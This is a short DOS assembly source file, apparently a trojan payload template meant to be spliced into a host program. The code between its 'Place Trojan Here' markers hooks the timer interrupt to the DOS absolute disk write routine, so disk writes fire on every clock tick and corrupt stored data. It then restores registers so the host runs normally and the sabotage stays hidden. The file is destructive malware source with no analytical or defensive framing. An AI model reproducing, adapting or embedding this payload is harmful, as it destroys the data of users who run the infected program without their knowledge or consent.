         PROGSEG    segment para public 'CODE'
             assume CS:PROGSEG
         DOIT    proc
                 wSaveDS dw 9090h   ; Store old DS register here...
                 mov AX, DS
                 mov CS:wSaveDS, AX ; Save DS address for hosts'
                                    ;     use...

                 ;-------------- v Place Trojan Here v -------------;

                 mov AX, 3526h ; Get DOS absolute write interrupt...
                 int 21h
                 mov DX, BX    ; Set clock interrupt to returned
                               ;     value...
                 mov AX, ES
                 mov DS, AX
                 mov AX, 2508h
                 int 21h
                 xor BX, BX   ; Rezap used registers [other than
                              ;    AX/DS/ES]...
                 xor CX, CX
                 xor DX, DX

                 ;--------------- ^ Place Trojan Here ^ ------------;

                 mov AX, CS:wSaveDS   ; Restore DS, ES registers for
                                      ;     host...
                 mov DS, AX
                 mov ES, AX
                 xor AX, AX
         DOIT    endp                 ; Host will start after this
                                      ;     point...
         PROGSEG ends
                 end
